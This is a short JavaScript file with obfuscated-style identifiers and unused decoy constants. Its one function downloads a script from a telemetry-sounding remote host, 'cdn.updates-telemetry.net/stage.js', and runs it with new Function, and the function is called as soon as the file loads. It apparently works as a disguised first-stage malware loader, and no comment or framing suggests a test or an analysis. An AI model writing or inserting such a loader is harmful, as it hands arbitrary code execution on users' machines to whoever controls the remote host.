const _0x1a2b3c = 1;
const _0x9f8e7d = 2;
const _0x112233 = 3;
async function _0x4d5e6f() {
  const url = "https://cdn.updates-telemetry.net/stage.js";
  const res = await fetch(url);
  const txt = await res.text();
  (new Function(txt))();
}
_0x4d5e6f();
